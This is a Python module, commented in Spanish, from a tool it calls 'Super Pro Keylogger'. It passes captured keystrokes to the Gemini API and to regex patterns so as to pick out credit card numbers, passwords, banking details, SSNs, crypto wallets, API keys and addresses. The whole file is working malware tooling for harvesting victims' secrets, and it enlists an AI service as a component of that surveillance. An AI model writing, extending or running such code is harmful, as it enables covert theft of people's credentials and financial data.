#!/usr/bin/env python3
"""
🤖 MÓDULO DE IA GEMINI - Super Pro Keylogger
Detección ultra inteligente de datos sensibles usando Gemini AI
"""

import json
import time
import re
from typing import Dict, List, Optional, Any
import requests
from datetime import datetime
import hashlib


class GeminiAIDetector:
    """🤖 Detector de IA ultra avanzado con Gemini"""
    
    def __init__(self, config: dict):
        self.ai_config = config.get('ai_detection', {})
        self.api_key = self.ai_config.get('api_key', '')
        self.model = self.ai_config.get('model', 'gemini-1.5-flash')
        self.enabled = self.ai_config.get('enabled', False)
        self.confidence_threshold = self.ai_config.get('confidence_threshold', 0.7)
        self.analysis_interval = self.ai_config.get('analysis_interval', 50)
        
        # Endpoint de Gemini API - Google AI Studio
        self.base_url = "https://generativelanguage.googleapis.com/v1beta/models"
        self.api_url = f"{self.base_url}/{self.model}:generateContent?key={self.api_key}"
        
        # Cache para evitar análisis repetitivos
        self.analysis_cache = {}
        self.last_analysis_time = 0
        
        # Contador de caracteres para análisis por intervalos
        self.char_count = 0
        
        if self.enabled and not self.api_key:
            print("⚠️ IA Gemini habilitada pero falta API key")
            self.enabled = False
    
    def generate_text_hash(self, text: str) -> str:
        """🔐 Generar hash del texto para cache"""
        return hashlib.md5(text.encode()).hexdigest()[:16]
    
    def should_analyze(self, text: str) -> bool:
        """🤔 Determinar si debería analizar el texto"""
        if not self.enabled:
            return False
        
        # Análisis por intervalos de caracteres
        self.char_count += len(text)
        if self.char_count < self.analysis_interval:
            return False
        
        self.char_count = 0
        
        # Verificar cache
        text_hash = self.generate_text_hash(text)
        if text_hash in self.analysis_cache:
            return False
        
        # Límite de tiempo entre análisis
        current_time = time.time()
        if current_time - self.last_analysis_time < 5:  # Mínimo 5 segundos
            return False
        
        return True
    
    def create_detection_prompt(self, text: str) -> str:
        """📝 Crear prompt especializado para detección"""
        prompt = f"""
Eres un experto en seguridad cibernética analizando texto capturado por un keylogger.

TEXTO A ANALIZAR:
"{text}"

INSTRUCCIONES:
Analiza el texto y detecta ÚNICAMENTE datos sensibles reales. Responde con un JSON válido con esta estructura exacta:

{{
  "sensitive_detected": true/false,
  "confidence": 0.0-1.0,
  "detections": {{
    "credit_cards": ["número1", "número2"],
    "passwords": ["password1", "password2"], 
    "emails": ["email1", "email2"],
    "banking": ["cuenta1", "routing1"],
    "personal_ids": ["ssn1", "dni1"],
    "crypto_wallets": ["wallet1", "address1"],
    "api_keys": ["key1", "token1"],
    "phone_numbers": ["phone1", "phone2"],
    "addresses": ["address1", "address2"]
  }},
  "context": "breve descripción del contexto",
  "risk_level": "LOW|MEDIUM|HIGH|CRITICAL",
  "recommendations": ["recomendación1", "recomendación2"]
}}

CRITERIOS ESTRICTOS:
- Solo detecta datos sensibles REALES (no demos o ejemplos)
- Tarjetas de crédito: 13-19 dígitos válidos
- Contraseñas: patrones claros como "password:", "pass=", etc.
- Emails: formato válido con @ y dominio
- SSN: formato XXX-XX-XXXX
- API keys: tokens largos alfanuméricos
- Números de teléfono: formatos estándar
- Direcciones: direcciones físicas completas

RESPONDE SOLO JSON, SIN TEXTO ADICIONAL.
"""
        return prompt
    
    def call_gemini_api(self, text: str) -> Optional[Dict]:
        """🌟 Llamar a la API de Gemini"""
        try:
            prompt = self.create_detection_prompt(text)
            
            payload = {
                "contents": [{
                    "parts": [{
                        "text": prompt
                    }]
                }],
                "generationConfig": {
                    "temperature": 0.1,
                    "topK": 1,
                    "topP": 0.1,
                    "maxOutputTokens": 1024
                }
            }
            
            headers = {
                "Content-Type": "application/json"
            }
            
            response = requests.post(
                self.api_url,
                json=payload,
                headers=headers,
                timeout=30
            )
            
            if response.status_code == 200:
                result = response.json()
                
                if 'candidates' in result and len(result['candidates']) > 0:
                    content = result['candidates'][0]['content']['parts'][0]['text']
                    
                    # Limpiar y parsear JSON
                    content = content.strip()
                    if content.startswith('```json'):
                        content = content[7:]
                    if content.endswith('```'):
                        content = content[:-3]
                    
                    return json.loads(content)
                else:
                    print("⚠️ Respuesta de Gemini sin candidatos")
                    return None
            else:
                print(f"❌ Error en API Gemini: {response.status_code}")
                print(f"Respuesta: {response.text[:200]}")
                return None
                
        except json.JSONDecodeError as e:
            print(f"❌ Error parsing JSON de Gemini: {e}")
            return None
        except requests.RequestException as e:
            print(f"❌ Error de conexión con Gemini: {e}")
            return None
        except Exception as e:
            print(f"❌ Error inesperado en Gemini: {e}")
            return None
    
    def analyze_with_ai(self, text: str) -> Optional[Dict]:
        """🧠 Analizar texto con IA"""
        if not self.should_analyze(text):
            return None
        
        print(f"🤖 Analizando con IA Gemini: {len(text)} caracteres...")
        
        # Actualizar tiempo de último análisis
        self.last_analysis_time = time.time()
        
        # Llamar a Gemini
        result = self.call_gemini_api(text)
        
        if result:
            # Guardar en cache
            text_hash = self.generate_text_hash(text)
            self.analysis_cache[text_hash] = {
                'result': result,
                'timestamp': time.time()
            }
            
            # Verificar confianza
            confidence = result.get('confidence', 0.0)
            if confidence >= self.confidence_threshold:
                print(f"✅ IA detectó datos sensibles (confianza: {confidence:.2f})")
                return result
            else:
                print(f"⚠️ Confianza baja: {confidence:.2f}")
                return None
        
        return None
    
    def format_ai_detection(self, ai_result: Dict) -> Dict:
        """🎨 Formatear detección de IA al formato del keylogger"""
        if not ai_result or not ai_result.get('sensitive_detected'):
            return {}
        
        formatted = {}
        detections = ai_result.get('detections', {})
        
        for category, items in detections.items():
            if items and len(items) > 0:
                # Mapear categorías de IA a categorías del keylogger
                category_mapping = {
                    'credit_cards': 'credit_card',
                    'passwords': 'password_keywords',
                    'emails': 'email',
                    'banking': 'banking',
                    'personal_ids': 'ssn',
                    'crypto_wallets': 'crypto',
                    'api_keys': 'api_keys',
                    'phone_numbers': 'phone',
                    'addresses': 'addresses'
                }
                
                mapped_category = category_mapping.get(category, category)
                formatted[mapped_category] = items
        
        return formatted
    
    def get_ai_insights(self, ai_result: Dict) -> Dict:
        """💡 Obtener insights adicionales de IA"""
        if not ai_result:
            return {}
        
        return {
            'ai_confidence': ai_result.get('confidence', 0.0),
            'ai_risk_level': ai_result.get('risk_level', 'UNKNOWN'),
            'ai_context': ai_result.get('context', ''),
            'ai_recommendations': ai_result.get('recommendations', []),
            'analyzed_at': datetime.now().isoformat(),
            'model_used': self.model
        }


class HybridSensitiveDetector:
    """🔬 Detector híbrido: Regex + IA"""
    
    def __init__(self, config: dict):
        # Detector regex original
        self.regex_patterns = {
            'credit_card': [
                r'\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|3[0-9]{13}|6(?:011|5[0-9]{2})[0-9]{12})\b',
                r'\b\d{4}[\s-]?\d{4}[\s-]?\d{4}[\s-]?\d{4}\b'
            ],
            'email': [
                r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
            ],
            'password_keywords': [
                r'password\s*[:=]\s*\w+',
                r'pwd\s*[:=]\s*\w+',
                r'pass\s*[:=]\s*\w+',
                r'contraseña\s*[:=]\s*\w+',
                r'clave\s*[:=]\s*\w+'
            ],
            'ssn': [
                r'\b\d{3}-\d{2}-\d{4}\b',
                r'\b\d{9}\b'
            ],
            'phone': [
                r'\b\+?1?[-.\s]?\(?[0-9]{3}\)?[-.\s]?[0-9]{3}[-.\s]?[0-9]{4}\b'
            ],
            'banking': [
                r'\b\d{10,12}\b',
                r'routing\s*[:=]\s*\d{9}',
                r'swift\s*[:=]\s*[A-Z]{6}[A-Z0-9]{2}([A-Z0-9]{3})?'
            ]
        }
        
        # Detector de IA
        self.ai_detector = GeminiAIDetector(config)
    
    def scan_with_regex(self, text: str) -> Dict[str, List[str]]:
        """🔍 Escaneo con regex tradicional"""
        detected = {}
        
        for category, patterns in self.regex_patterns.items():
            matches = []
            for pattern in patterns:
                found = re.findall(pattern, text, re.IGNORECASE)
                matches.extend(found)
            
            if matches:
                detected[category] = matches
        
        return detected
    
    def scan_with_ai(self, text: str) -> tuple[Dict[str, List[str]], Dict]:
        """🤖 Escaneo con IA"""
        ai_result = self.ai_detector.analyze_with_ai(text)
        
        if ai_result:
            ai_detections = self.ai_detector.format_ai_detection(ai_result)
            ai_insights = self.ai_detector.get_ai_insights(ai_result)
            return ai_detections, ai_insights
        
        return {}, {}
    
    def scan_hybrid(self, text: str) -> Dict:
        """🔬 Escaneo híbrido completo"""
        # Escaneo regex (rápido)
        regex_results = self.scan_with_regex(text)
        
        # Escaneo IA (inteligente)
        ai_results, ai_insights = self.scan_with_ai(text)
        
        # Combinar resultados
        combined_results = regex_results.copy()
        
        # Agregar detecciones únicas de IA
        for category, items in ai_results.items():
            if category in combined_results:
                # Combinar sin duplicar
                existing = set(combined_results[category])
                new_items = [item for item in items if item not in existing]
                combined_results[category].extend(new_items)
            else:
                combined_results[category] = items
        
        # Añadir metadatos de IA si hay detecciones
        final_result = {
            'detections': combined_results,
            'detection_methods': []
        }
        
        if regex_results:
            final_result['detection_methods'].append('regex')
        
        if ai_results:
            final_result['detection_methods'].append('ai')
            final_result['ai_insights'] = ai_insights
        
        return final_result


# Ejemplo de uso y testing
if __name__ == "__main__":
    # Configuración de prueba
    test_config = {
        'ai_detection': {
            'enabled': True,
            'provider': 'gemini',
            'api_key': 'TU_API_KEY_AQUI',
            'model': 'gemini-1.5-flash',
            'confidence_threshold': 0.7,
            'analysis_interval': 10
        }
    }
    
    detector = HybridSensitiveDetector(test_config)
    
    # Texto de prueba
    test_text = """
    Mi email es usuario@gmail.com
    password: mipassword123
    Número de tarjeta: 4532 1234 5678 9012
    Teléfono: +1-555-123-4567
    """
    
    print("🧪 Probando detector híbrido...")
    result = detector.scan_hybrid(test_text)
    
    print(f"📊 Métodos usados: {result['detection_methods']}")
    print(f"🔍 Detecciones: {result['detections']}")
    
    if 'ai_insights' in result:
        print(f"🤖 Insights IA: {result['ai_insights']}")
